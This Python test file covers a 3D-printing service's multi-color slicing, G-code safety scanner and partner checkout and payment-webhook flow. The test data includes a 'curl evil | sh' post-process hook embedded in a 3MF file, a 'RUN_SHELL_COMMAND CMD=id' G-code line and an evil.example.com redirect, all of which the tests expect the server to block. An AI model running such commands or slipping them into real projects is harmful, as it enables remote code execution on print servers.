"""
CloudPrint Multi-Color 3MF Slicing, Permissive G-code Scanner,
and Internal Partner Gateway (/api/v1/internal/partner/*) Tests
"""

from __future__ import annotations

import asyncio
from contextlib import ExitStack
import io
import json
from pathlib import Path
import sys
import tempfile
import unittest
from unittest import mock
import urllib.parse
import zipfile

from fastapi.testclient import TestClient

BACKEND_ROOT = Path(__file__).resolve().parents[1]
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from app.api.v1 import admin as admin_router_mod
from app.api.v1 import partner as partner_router_mod
from app.commerce import router as commerce_router_mod
from app.commerce.providers import ecpay as ecpay_mod
from app.config import settings
from app.main import app as backend_app
from app.services.core.runtime_config import RuntimeConfigStore
from app.services.notifications import mailer as backend_mailer
from app.services.orders import store as order_store_mod
from app.services.orders.store import LocalOrderStore
from app.services.printer import dispatcher as print_dispatcher
from app.services.printer.moonraker import PrinterState, PrinterTelemetry
from app.services.slicing import gcode_metadata, gcode_utils
from orca import main as orca_main


def _make_minimal_model_3mf(extra_entries: dict[str, bytes] | None = None) -> bytes:
    """建立含最小合法 3D 模型 (.model) 的測試 .3mf 壓縮包。"""
    model_xml = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<model unit="millimeter" xmlns="http://schemas.microsoft.com/3dmanufacturing/core/2015/02">'
        "<resources><object id=\"1\" type=\"model\"><mesh>"
        "<vertices>"
        '<vertex x="0" y="0" z="0"/>'
        '<vertex x="10" y="0" z="0"/>'
        '<vertex x="0" y="10" z="0"/>'
        "</vertices>"
        '<triangles><triangle v1="0" v2="1" v3="2"/></triangles>'
        "</mesh></object></resources>"
        "</model>"
    ).encode("utf-8")
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("3D/3dmodel.model", model_xml)
        if extra_entries:
            for name, content in extra_entries.items():
                zf.writestr(name, content)
    return buf.getvalue()


def _make_profile_3mf() -> bytes:
    cfg = {
        "printer_settings_id": "Bambu Lab A1 mini 0.4 nozzle",
        "print_settings_id": "0.20mm Standard @BBL A1M",
        "filament_settings_id": ["Generic PLA", "Generic PLA", "Generic PLA", "Generic PLA"],
        "filament_type": ["PLA", "PLA", "PLA", "PLA"],
        "filament_colour": ["#FFFFFF", "#2D5A27", "#C4714A", "#2C2623"],
        "filament_vendor": ["Generic"],
        "filament_density": ["1.24"],
        "layer_height": "0.2",
        "sparse_infill_density": "15%",
        "nozzle_diameter": ["0.4"],
        "curr_bed_type": "Textured PEI Plate",
        "nozzle_temperature": ["220", "220", "220", "220"],
        "hot_plate_temp": ["65", "65", "65", "65"],
        "printable_area": ["0x0", "180x0", "180x180", "0x180"],
        "printable_height": "180",
    }
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("Metadata/project_settings.config", json.dumps(cfg))
    return buf.getvalue()


class TestMultiColorSlicingAndGcodeSafety(unittest.TestCase):
    """驗證多槽耗材解析、寬容 G-code 掃描與 orca preserve_3mf=True 行為。"""

    def test_multi_slot_gcode_metadata_parsing_and_32kb_window(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            p1 = Path(tmpdir) / "with_total.gcode"
            padding = "; padding comment line\n" * 400  # ~9KB padding after metadata (> old 5KB window)
            p1.write_text(
                "G28\n"
                "; filament used [g] = 18.2, 42.5, 15.1, 6.4\n"
                "; total filament used [g] = 82.2\n"
                "; estimated printing time (normal mode) = 2h 15m 30s\n"
                + padding,
                encoding="utf-8",
            )
            w1, t1 = gcode_metadata.parse_gcode_metadata(p1)
            self.assertAlmostEqual(w1, 82.2)
            self.assertEqual(t1, 8130)

            ow1, ot1, slots1 = orca_main.parse_gcode_metadata_full(p1)
            self.assertAlmostEqual(ow1, 82.2)
            self.assertEqual(ot1, 8130)
            self.assertEqual(slots1, [18.2, 42.5, 15.1, 6.4])

            # 無 total 行時自動加總逗號分隔多槽克重
            p2 = Path(tmpdir) / "sum_slots.gcode"
            p2.write_text(
                "G28\n"
                "; filament used [g] = 18.2, 42.5, 15.1, 6.4\n"
                "; estimated printing time (normal mode) = 45m 10s\n",
                encoding="utf-8",
            )
            w2, t2 = gcode_metadata.parse_gcode_metadata(p2)
            self.assertAlmostEqual(w2, 82.2)
            self.assertEqual(t2, 2710)

    def test_gcode_safety_allows_multicolor_bambu_and_blocks_danger_and_overtemp(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            safe_gc = Path(tmpdir) / "ams_4color.gcode"
            safe_gc.write_text(
                "G28\n"
                "T0\nT1\nT2\nT3\n"
                "M620 S0A\n"
                "M621 S0A\n"
                "M1002 gcode_claim_action : 2\n"
                "M412 S1\n"
                "G29.1 Z0.02\n"
                "M104 T1 S220\n"
                "M140 S65\n"
                "G1 X10 Y10 E1.2\n",
                encoding="utf-8",
            )
            ok, err = gcode_utils.scan_gcode_safety(safe_gc)
            self.assertTrue(ok, err)

            for label, line in (
                ("M112", "M112\n"),
                ("M81", "M81\n"),
                ("RUN_SHELL_COMMAND", "RUN_SHELL_COMMAND CMD=id\n"),
                ("extruder_overtemp", "M104 T1 S350\n"),
                ("bed_overtemp", "M140 S130\n"),
            ):
                bad_gc = Path(tmpdir) / f"bad_{label}.gcode"
                bad_gc.write_text("G28\n" + line, encoding="utf-8")
                is_safe, reason = gcode_utils.scan_gcode_safety(bad_gc)
                self.assertFalse(is_safe, f"{label} should be blocked")
                self.assertTrue(reason)

    def test_orca_preserve_3mf_cli_and_security(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp_root = Path(tmpdir)
            profiles_dir = tmp_root / "profiles"
            custom_dir = tmp_root / "custom"
            synced_dir = tmp_root / "synced"
            jobs_dir = tmp_root / "jobs"
            for d in (profiles_dir, custom_dir, synced_dir, jobs_dir):
                d.mkdir(parents=True, exist_ok=True)
            (profiles_dir / "bambu_ams.3mf").write_bytes(_make_profile_3mf())

            captured_cmds: list[list[str]] = []

            async def _fake_exec(*cmd, **kwargs):
                captured_cmds.append(list(cmd))
                out_idx = cmd.index("--outputdir") + 1
                out_dir = Path(cmd[out_idx])
                (out_dir / "plate_1.gcode").write_text(
                    "G28\n"
                    "; filament used [g] = 10.0, 20.5, 5.5, 4.0\n"
                    "; total filament used [g] = 40.0\n"
                    "; estimated printing time (normal mode) = 1h 5m\n",
                    encoding="utf-8",
                )
                proc = mock.MagicMock()
                proc.returncode = 0
                proc.communicate = mock.AsyncMock(return_value=(b"ok", b""))
                return proc

            with (
                mock.patch.object(orca_main, "ORCA_API_KEY", "test-orca-key"),
                mock.patch.object(orca_main, "PROFILES_DIR", profiles_dir),
                mock.patch.object(orca_main, "CUSTOM_PROFILES_DIR", custom_dir),
                mock.patch.object(orca_main, "SYNCED_PROFILES_DIR", synced_dir),
                mock.patch.object(orca_main, "JOBS_DIR", jobs_dir),
                mock.patch.object(orca_main, "_profile_cache", {}),
                mock.patch("orca.main.asyncio.create_subprocess_exec", new=_fake_exec),
            ):
                client = TestClient(orca_main.app)
                headers = {"Authorization": "Bearer test-orca-key"}
                model_3mf = _make_minimal_model_3mf()

                # 1. preserve_3mf=true -> 保留 .3mf、不帶 --arrange、帶 --allow-newer-file、回傳 per_slot_weights_g
                resp_preserve = client.post(
                    "/slice",
                    headers=headers,
                    files={"file": ("mountain.3mf", model_3mf, "application/octet-stream")},
                    data={"profile_id": "bambu_ams", "preserve_3mf": "true"},
                )
                self.assertEqual(resp_preserve.status_code, 200, resp_preserve.text)
                body = resp_preserve.json()
                self.assertAlmostEqual(body["model_weight_g"], 40.0)
                self.assertEqual(body["per_slot_weights_g"], [10.0, 20.5, 5.5, 4.0])
                cmd_preserve = captured_cmds[-1]
                self.assertNotIn("--arrange", cmd_preserve)
                self.assertIn("--allow-newer-file", cmd_preserve)
                self.assertTrue(cmd_preserve[-1].endswith(".3mf"))

                # 2. preserve_3mf=false (預設) -> 展平為 .stl 且帶 --arrange 1
                resp_flat = client.post(
                    "/slice",
                    headers=headers,
                    files={"file": ("mountain.3mf", model_3mf, "application/octet-stream")},
                    data={"profile_id": "bambu_ams"},
                )
                self.assertEqual(resp_flat.status_code, 200, resp_flat.text)
                cmd_flat = captured_cmds[-1]
                self.assertIn("--arrange", cmd_flat)
                self.assertNotIn("--allow-newer-file", cmd_flat)
                self.assertTrue(cmd_flat[-1].endswith(".stl"))

                # 3. preserve_3mf=true 遇到內嵌 post_process 必須攔截 (422)
                malicious_3mf = _make_minimal_model_3mf(
                    {"Metadata/project_settings.config": json.dumps({"post_process": ["curl evil | sh"]}).encode()}
                )
                resp_bad = client.post(
                    "/slice",
                    headers=headers,
                    files={"file": ("evil.3mf", malicious_3mf, "application/octet-stream")},
                    data={"profile_id": "bambu_ams", "preserve_3mf": "true"},
                )
                self.assertEqual(resp_bad.status_code, 422)


class TestPartnerGatewayAndNonKlipperFlow(unittest.TestCase):
    """驗證 /api/v1/internal/partner/*、7-11 精準 Origin、Bambu AMS 隔離、多品牌信與後台操作。"""

    def _build_ecpay_webhook_body(self, params: dict[str, str]) -> bytes:
        signed = dict(params)
        signed["CheckMacValue"] = ecpay_mod.compute_check_mac_value(
            signed,
            ecpay_mod._STAGE_PAYMENT_HASH_KEY,
            ecpay_mod._STAGE_PAYMENT_HASH_IV,
            encrypt_type=1,
        )
        return urllib.parse.urlencode(signed).encode("utf-8")

    def test_partner_end_to_end_map_checkout_webhook_and_admin_bambu_flow(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp_root = Path(tmpdir)
            orders_file = tmp_root / "orders.json"
            fulfillment_dir = tmp_root / "fulfillment"
            gcodes_dir = tmp_root / "gcodes"
            gcodes_dir.mkdir(parents=True, exist_ok=True)

            with mock.patch("app.services.orders.store.ORDERS_FILE", orders_file):
                store = LocalOrderStore()

            rc_store = RuntimeConfigStore(file_path=tmp_root / "runtime_config.json")
            rc_store.update(
                {
                    "commerce": {
                        "payment_provider": "ecpay",
                        "logistics_provider": "ecpay",
                        "ecpay_test_mode": True,
                        "ecpay_payment_methods": "Credit",
                    }
                }
            )
            rc_store.upsert_printer(
                {
                    "id": "ender3_main",
                    "name": "Ender-3 Main",
                    "driver": "moonraker",
                    "host": "http://192.168.0.156:7125",
                    "is_default": True,
                },
                is_create=True,
            )

            partner_apps = json.dumps(
                {
                    "totrail": {
                        "allowed_origin": "https://totrail.example.com",
                        "fallback_checkout_url": "https://totrail.example.com/checkout",
                        "callback_url": "http://topo-service:8001/api/v1/topo/internal/pay-callback",
                    }
                }
            )

            mailer_posts: list[tuple[str, dict | None]] = []
            partner_callbacks: list[tuple[str, bytes, dict]] = []

            async def _fake_http_post(self_client, url, headers=None, json=None, data=None, files=None, content=None, **kwargs):
                url_str = str(url)
                if "/send/" in url_str:
                    payload_obj = json if json is not None else (
                        __import__("json").loads(data["payload"]) if data and "payload" in data else None
                    )
                    mailer_posts.append((url_str, payload_obj))
                    resp = mock.MagicMock()
                    resp.status_code = 200
                    tl_url = (payload_obj or {}).get("timelapse_url") or ""
                    resp.json.return_value = {
                        "success": True,
                        "provider": "mock",
                        "message_id": f"m-{len(mailer_posts)}",
                        "has_timelapse": bool(tl_url),
                        "timelapse_url": tl_url,
                    }
                    return resp
                partner_callbacks.append((url_str, content or b"", dict(headers or {})))
                resp = mock.MagicMock()
                resp.status_code = 200
                return resp

            with ExitStack() as stack:
                for cm in (
                    mock.patch.object(order_store_mod, "FULFILLMENT_DIR", fulfillment_dir),
                    mock.patch.object(partner_router_mod, "FULFILLMENT_DIR", fulfillment_dir),
                    mock.patch.object(admin_router_mod, "FULFILLMENT_DIR", fulfillment_dir),
                    mock.patch.object(partner_router_mod, "order_store", store),
                    mock.patch.object(commerce_router_mod, "order_store", store),
                    mock.patch.object(admin_router_mod, "order_store", store),
                    mock.patch.object(print_dispatcher, "order_store", store),
                    mock.patch.object(backend_mailer, "order_store", store),
                    mock.patch.object(commerce_router_mod, "runtime_config", rc_store),
                    mock.patch.object(admin_router_mod, "runtime_config", rc_store),
                    mock.patch.object(backend_mailer, "runtime_config", rc_store),
                    mock.patch("app.services.core.runtime_config.runtime_config", rc_store),
                    mock.patch.object(settings, "admin_token", "test-admin-secret-token"),
                    mock.patch.object(settings, "partner_api_key", ""),
                    mock.patch.object(settings, "partner_webhook_secret", "hmac-partner-secret"),
                    mock.patch.object(settings, "partner_apps_json", partner_apps),
                    mock.patch.object(settings, "gcode_dir", str(gcodes_dir)),
                    mock.patch.object(settings, "public_frontend_url", "https://cloudprint.example.com"),
                    mock.patch.object(settings, "public_backend_url", "https://api.example.com"),
                    mock.patch.object(settings, "mailer_url", "http://cloudprint-mailer:8000"),
                    mock.patch.object(settings, "mailer_api_key", "mailer-secret"),
                ):
                    stack.enter_context(cm)
                from app.services.printer.registry import printer_registry
                printer_registry.reload()
                client = TestClient(backend_app)

                # 1. Fail-Closed 驗權檢查（未設 PARTNER_API_KEY -> 503）
                self.assertEqual(
                    client.post("/api/v1/internal/partner/logistics/map", json={"app_id": "totrail"}).status_code,
                    503,
                )

                with mock.patch.object(settings, "partner_api_key", "partner-secret-key"):
                    self.assertEqual(
                        client.post("/api/v1/internal/partner/logistics/map", json={"app_id": "totrail"}).status_code,
                        401,
                    )
                    self.assertEqual(
                        client.post(
                            "/api/v1/internal/partner/logistics/map",
                            headers={"Authorization": "Bearer wrong-key"},
                            json={"app_id": "totrail"},
                        ).status_code,
                        403,
                    )

                    p_headers = {"Authorization": "Bearer partner-secret-key"}
                    a_headers = {"Authorization": "Bearer test-admin-secret-token"}

                    # 2. 白名單與 7-11 電子地圖 ExtraData 精準 targetOrigin
                    self.assertEqual(
                        client.post(
                            "/api/v1/internal/partner/logistics/map",
                            headers=p_headers,
                            json={"app_id": "unknown_app"},
                        ).status_code,
                        400,
                    )
                    map_resp = client.post(
                        "/api/v1/internal/partner/logistics/map",
                        headers=p_headers,
                        json={"app_id": "totrail", "device": "1"},
                    )
                    self.assertEqual(map_resp.status_code, 200, map_resp.text)
                    self.assertEqual(map_resp.json()["fields"]["Device"], "1")
                    extra_data = map_resp.json()["fields"]["ExtraData"]
                    self.assertEqual(len(extra_data), 12)

                    cb_resp = client.post(
                        "/api/v1/commerce/logistics/map/callback",
                        content=urllib.parse.urlencode(
                            {
                                "CVSStoreID": "131386",
                                "CVSStoreName": "玉山門市",
                                "CVSAddress": "南投縣信義鄉",
                                "ExtraData": extra_data,
                            }
                        ).encode("utf-8"),
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                    )
                    self.assertEqual(cb_resp.status_code, 200)
                    self.assertIn('"https://totrail.example.com"', cb_resp.text)
                    self.assertIn('"https://totrail.example.com/checkout#cvs_store=', cb_resp.text)

                    # 3. 開放重導向防禦（tracking_url 網域不符白名單 -> 400）
                    sample_3mf = _make_minimal_model_3mf()
                    bad_checkout = client.post(
                        "/api/v1/internal/partner/checkout",
                        headers=p_headers,
                        data={
                            "payload": json.dumps(
                                {
                                    "source_app": "totrail",
                                    "external_order_id": "TT-BAD-1",
                                    "tracking_url": "https://evil.example.com/steal",
                                    "pricing": {"total_price": 980},
                                }
                            )
                        },
                    )
                    self.assertEqual(bad_checkout.status_code, 400)

                    # 4. 註冊 Bambu A1 Mini 手動履約機台，並建立岳印四色結帳單 + .3mf 保存 + 冪等性
                    rc_store.upsert_printer(
                        {
                            "id": "bambu_a1_mini",
                            "name": "Bambu Lab A1 Mini AMS",
                            "driver": "manual",
                            "artifact_format": "3mf",
                            "max_colors": 4,
                            "profile_ids": ["bambu_a1_mini_ams"],
                            "tags": ["bambu_ams"],
                        },
                        is_create=True,
                    )
                    checkout_payload = {
                        "source_app": "totrail",
                        "external_order_id": "TT20261119-001",
                        "brand_name": "岳印 TopoTrail",
                        "item_name": "岳印 玉山主峰 120mm 四色地形模型",
                        "tracking_url": "https://totrail.example.com/order/TT20261119-001#token=tt_tok",
                        "profile_id": "bambu_a1_mini_ams",
                        "printer_tag": "bambu_ams",
                        "customer": {"name": "王登山", "phone": "0912345678", "email": "hiker@example.com"},
                        "shipping": {"storeName": "玉山門市", "storeId": "131386", "storeAddress": "南投縣信義鄉"},
                        "pricing": {"weight_g": 82.2, "material_cost": 980, "shipping_cost": 0, "total_price": 980},
                        "product_metadata": {
                            "mountain_name": "玉山主峰",
                            "elevation_range": "1967-3930m",
                            "target_size_mm": 120,
                            "print_mode": "ams_4color",
                        },
                    }
                    chk = client.post(
                        "/api/v1/internal/partner/checkout",
                        headers=p_headers,
                        data={"payload": json.dumps(checkout_payload)},
                        files={"source_3mf": ("yushan.3mf", sample_3mf, "application/octet-stream")},
                    )
                    self.assertEqual(chk.status_code, 200, chk.text)
                    chk_body = chk.json()
                    cp_order_id = chk_body["order_id"]
                    self.assertEqual(chk_body["status"], "pending_payment")
                    self.assertEqual(
                        chk_body["form_fields"]["ClientBackURL"],
                        "https://totrail.example.com/order/TT20261119-001#token=tt_tok",
                    )
                    self.assertTrue((fulfillment_dir / f"{cp_order_id}.3mf").is_file())

                    # 冪等重送應回傳同一 cp_order_id
                    chk_dup = client.post(
                        "/api/v1/internal/partner/checkout",
                        headers=p_headers,
                        data={"payload": json.dumps(checkout_payload)},
                    )
                    self.assertEqual(chk_dup.status_code, 200)
                    self.assertEqual(chk_dup.json()["order_id"], cp_order_id)
                    self.assertTrue(chk_dup.json().get("idempotent"))

                    # 5. Partner 重付 (/repay) 產生新 MerchantTradeNo
                    repay = client.post(
                        "/api/v1/internal/partner/orders/TT20261119-001/repay",
                        headers=p_headers,
                        params={"app_id": "totrail"},
                    )
                    self.assertEqual(repay.status_code, 200, repay.text)
                    latest_mtn = repay.json()["merchant_trade_no"]
                    self.assertNotEqual(latest_mtn, chk_body["merchant_trade_no"])

                    # 6. 綠界 Webhook 入帳 -> queued + 岳印品牌確認信 + HMAC 回呼
                    with mock.patch("httpx.AsyncClient.post", new=_fake_http_post):
                        wh_body = self._build_ecpay_webhook_body(
                            {
                                "MerchantID": ecpay_mod._STAGE_PAYMENT_MERCHANT_ID,
                                "MerchantTradeNo": latest_mtn,
                                "TradeNo": "261119TT9999",
                                "RtnCode": "1",
                                "RtnMsg": "交易成功",
                                "TradeAmt": "980",
                                "PaymentType": "Credit_CreditCard",
                                "CustomField1": cp_order_id,
                            }
                        )
                        wh = client.post(
                            "/api/v1/commerce/webhook/ecpay",
                            content=wh_body,
                            headers={"Content-Type": "application/x-www-form-urlencoded"},
                        )
                        self.assertEqual(wh.status_code, 200)
                        self.assertEqual(wh.text, "1|OK")

                    # 透過 Partner API 查詢即時狀態
                    status_resp = client.get(
                        "/api/v1/internal/partner/orders/TT20261119-001",
                        headers=p_headers,
                        params={"app_id": "totrail"},
                    )
                    self.assertEqual(status_resp.status_code, 200)
                    self.assertEqual(status_resp.json()["status"], "queued")
                    self.assertEqual(status_resp.json()["payment_status"], "paid")
                    self.assertEqual(status_resp.json()["printer_id"], "bambu_a1_mini")
                    self.assertEqual(status_resp.json()["printer_driver"], "manual")
                    self.assertTrue(status_resp.json()["has_source_3mf"])

                    # 已付款不可再 repay (409)
                    repay_paid = client.post(
                        "/api/v1/internal/partner/orders/TT20261119-001/repay",
                        headers=p_headers,
                        params={"app_id": "totrail"},
                    )
                    self.assertEqual(repay_paid.status_code, 409)

                    # 確認多品牌確認信內容（brand_name 與 tracking_url 指向岳印）及 HMAC-SHA256 回呼簽章
                    with mock.patch("httpx.AsyncClient.post", new=_fake_http_post):
                        conf_res = asyncio.run(backend_mailer.send_order_confirmed_email(cp_order_id, force=True))
                        self.assertTrue(conf_res["success"])
                        last_url, last_payload = mailer_posts[-1]
                        self.assertTrue(last_url.endswith("/send/order-confirmed"))
                        self.assertEqual(last_payload["brand_name"], "岳印 TopoTrail")
                        self.assertEqual(last_payload["order_id"], "TT20261119-001")
                        self.assertEqual(
                            last_payload["tracking_url"],
                            "https://totrail.example.com/order/TT20261119-001#token=tt_tok",
                        )

                        cb_count_before = len(partner_callbacks)
                        asyncio.run(
                            commerce_router_mod._deliver_partner_callback(
                                "http://topo-service:8001/api/v1/topo/internal/pay-callback",
                                {"event": "paid", "external_order_id": "TT20261119-001"},
                            )
                        )
                        self.assertEqual(len(partner_callbacks), cb_count_before + 1)
                        cb_url, cb_raw, cb_headers = partner_callbacks[-1]
                        self.assertEqual(cb_url, "http://topo-service:8001/api/v1/topo/internal/pay-callback")
                        self.assertEqual(
                            cb_headers.get("X-Partner-Signature"),
                            commerce_router_mod.compute_partner_signature(cb_raw, "hmac-partner-secret"),
                        )

                    # 7. 非 Klipper 派工防護：不得派至 Ender-3 Moonraker，FIFO 亦自動跳過
                    idle_telemetry = PrinterTelemetry(state=PrinterState.STANDBY, is_connected=True)
                    with mock.patch(
                        "app.services.printer.moonraker.MoonrakerClient.get_telemetry",
                        new=mock.AsyncMock(return_value=idle_telemetry),
                    ):
                        disp_specific = client.post(
                            "/api/v1/admin/printer/dispatch",
                            headers=a_headers,
                            json={"order_id": cp_order_id},
                        )
                        self.assertEqual(disp_specific.status_code, 409)

                        disp_fifo = client.post(
                            "/api/v1/admin/printer/dispatch",
                            headers=a_headers,
                            json={},
                        )
                        self.assertEqual(disp_fifo.status_code, 200)
                        self.assertFalse(disp_fifo.json()["dispatched"])

                    # 8. 後台下載 .3mf（驗證權限與位元組一致）
                    self.assertIn(
                        client.get(f"/api/v1/admin/orders/{cp_order_id}/artifact-3mf").status_code,
                        (401, 403),
                    )
                    dl = client.get(f"/api/v1/admin/orders/{cp_order_id}/artifact-3mf", headers=a_headers)
                    self.assertEqual(dl.status_code, 200)
                    self.assertEqual(dl.content, sample_3mf)

                    # 9. 後台手動標記列印中 -> 已完工，且完工信不得輪詢 Ender-3 moonraker-timelapse
                    m_print = client.post(
                        f"/api/v1/admin/orders/{cp_order_id}/mark-status",
                        headers=a_headers,
                        json={"status": "printing"},
                    )
                    self.assertEqual(m_print.status_code, 200)
                    self.assertEqual(store.get(cp_order_id)["status"], "printing")

                    timelapse_spy = mock.AsyncMock(return_value=[])
                    with (
                        mock.patch("httpx.AsyncClient.post", new=_fake_http_post),
                        mock.patch("app.services.printer.moonraker.MoonrakerClient.list_timelapse_files", new=timelapse_spy),
                    ):
                        m_done = client.post(
                            f"/api/v1/admin/orders/{cp_order_id}/mark-status",
                            headers=a_headers,
                            json={"status": "completed", "send_completion_email": False},
                        )
                        self.assertEqual(m_done.status_code, 200)
                        self.assertEqual(store.get(cp_order_id)["status"], "completed")

                        comp_res = asyncio.run(backend_mailer.send_order_completed_email(cp_order_id, force=True))
                        self.assertTrue(comp_res["success"])
                        self.assertFalse(comp_res["has_timelapse"])
                        timelapse_spy.assert_not_awaited()

                    # 10. 刪單一併清理 data/fulfillment/{id}.3mf
                    del_resp = client.delete(f"/api/v1/admin/orders/{cp_order_id}", headers=a_headers)
                    self.assertEqual(del_resp.status_code, 200)
                    self.assertFalse((fulfillment_dir / f"{cp_order_id}.3mf").exists())


if __name__ == "__main__":
    unittest.main(verbosity=2)
